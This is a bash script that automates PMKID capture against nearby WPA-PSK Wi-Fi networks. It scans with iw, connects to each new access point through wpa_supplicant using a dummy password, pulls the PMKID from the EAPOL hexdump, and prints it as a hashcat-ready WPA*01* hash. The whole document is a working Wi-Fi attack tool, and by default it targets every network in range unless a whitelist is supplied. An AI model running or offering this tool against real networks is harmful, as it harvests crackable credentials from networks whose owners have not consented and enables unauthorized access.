#!/bin/bash

GREEN='\x1b[32m'
GREY='\x1b[90m'
RESET='\x1b[0m'

[ -z "$IFACE" ] && IFACE=wlan0
[ -z "$TIMEOUT" ] && TIMEOUT=15

mkdir /tmp/pmkid 2> /dev/null && chmod o+rw /tmp/pmkid

function connect(){
	bssid="$1"
	password="$2"
	cat <<EE > /tmp/pmkid/wpa_supplicant.conf
network={
    bssid=$bssid
    key_mgmt=WPA-PSK
    psk="$password"
}
EE
	eapol_m1=$(sudo timeout $TIMEOUT wpa_supplicant -i $IFACE -c /tmp/pmkid/wpa_supplicant.conf -dd -K | grep -m 1 'RX EAPOL - hexdump' --line-buffered)
	if [ -n "$eapol_m1" ]; then
		echo "$eapol_m1" | cut -d ' ' -f 110-126 | tr -d ' '
	fi
}

while :
do
  sudo ifconfig $IFACE up
  typeset -a bssids=()
  typeset -a essids=()
  typeset -a signals=()
  echo -ne $GREY'scanning...             \r'$RESET
  IFS=$'\x0a'
  for line in $(sudo iw dev $IFACE scan 2> /dev/null | egrep '^BSS|SSID:|signal:|Authentication' | tr $'\n' $'\t' | sed -e 's/BSS/\nBSS/g' | grep 'PSK')
  do
    IFS=$'\t' read -r bssid signal essid 2>/dev/null <<< $(echo -e "$line" | sed -rn 's/BSS (.+)\(.*\t+signal: (.*).00 dBm.*\t+SSID: ([^\t]+)\t.*/\1\t\2\t\3/p')
    if [ -n "$essid" ]; then
      #echo -e "[*] $bssid $signal $essid"
      bssids+=($bssid)
      essids+=($essid)
      signals+=($signal)
    fi
  done

  for ((i=0; i<${#bssids[@]}; i++))
  do
    echo -e "${essids[i]}"$'\t'"${bssids[i]}"$'\t'"${signals[i]}"
  done | sort -n -t $'\t' -k 3 -r | uniq > /tmp/pmkid/wpa_net.txt

  IFS=$'\x0a'
  for net in $(cat /tmp/pmkid/wpa_net.txt)
  do
  	IFS=$'\t' read -r essid bssid signal <<< $(echo "$net")
  	fgrep -q "$bssid" /tmp/pmkid/bssids_known.txt 1> /dev/null 2> /dev/null && continue
    [ -f /tmp/pmkid/whitelist.txt ] && ! fgrep -q -e "$bssid" -e "$essid" /tmp/pmkid/whitelist.txt && continue
    [ -f /tmp/pmkid/blacklist.txt ] && fgrep -q -e "$bssid" -e "$essid" /tmp/pmkid/blacklist.txt && continue
    echo -e "[*] $essid $bssid $signal"
    IFS=' '
    pmkid=$(connect "$bssid" '        ')
    if [ -n "$pmkid" ]; then
      ap=$(echo "$bssid" | tr -d ':')
      sta=$(ifconfig $IFACE | grep 'ether' | awk '{print $2}' | tr -d ':')
      essid=$(echo -n "$essid" | xxd -p)
      echo -e $GREEN"[+] WPA*01*$pmkid*$ap*$sta*$essid***"$RESET
    fi
    echo -e "$bssid" >> /tmp/pmkid/bssids_known.txt
    break
  done
done
